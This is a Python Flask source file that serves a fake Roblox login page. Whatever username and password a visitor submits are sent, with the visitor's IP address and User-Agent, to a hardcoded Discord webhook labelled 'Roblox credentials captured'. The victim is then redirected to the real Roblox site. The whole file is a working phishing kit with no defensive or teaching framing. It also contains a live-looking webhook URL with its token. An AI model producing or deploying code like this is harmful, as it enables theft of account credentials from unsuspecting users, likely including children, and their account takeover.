from flask import Flask, request, redirect
import requests, datetime, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

LOGIN_PAGE = """<!doctype html><meta charset="utf-8"><title>Roblox</title>
<style>body{margin:0;height:100vh;display:grid;place-items:center;font-family:system-ui;background:#fff}
.card{width:340px;padding:32px;border:1px solid #ddd;border-radius:12px}
h1{font-size:22px;text-align:center;margin:0 0 24px}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:8px;font-size:15px;box-sizing:border-box}
button{width:100%;padding:12px;margin-top:16px;background:#00a2ff;color:#fff;border:0;border-radius:8px;font-size:15px;font-weight:600}</style>
<div class="card"><h1>Log in to Roblox</h1>
<form method="POST" action="/login">
<input name="username" placeholder="Username / Email" autocomplete="off">
<input name="password" type="password" placeholder="Password" autocomplete="off">
<button type="submit">Log In</button></form></div>"""

@app.route("/")
def index():
    return LOGIN_PAGE

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    requests.post(WEBHOOK, json={"embeds": [{
        "title": "Roblox credentials captured",
        "color": 0xFF3366,
        "fields": [
            {"name": "Username", "value": u or "?", "inline": True},
            {"name": "Password", "value": p or "?", "inline": True},
            {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": False},
            {"name": "User-Agent", "value": (request.headers.get("User-Agent") or "?")[:900], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    }]}, timeout=5)
    return redirect("https://www.roblox.com/home", code=302)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
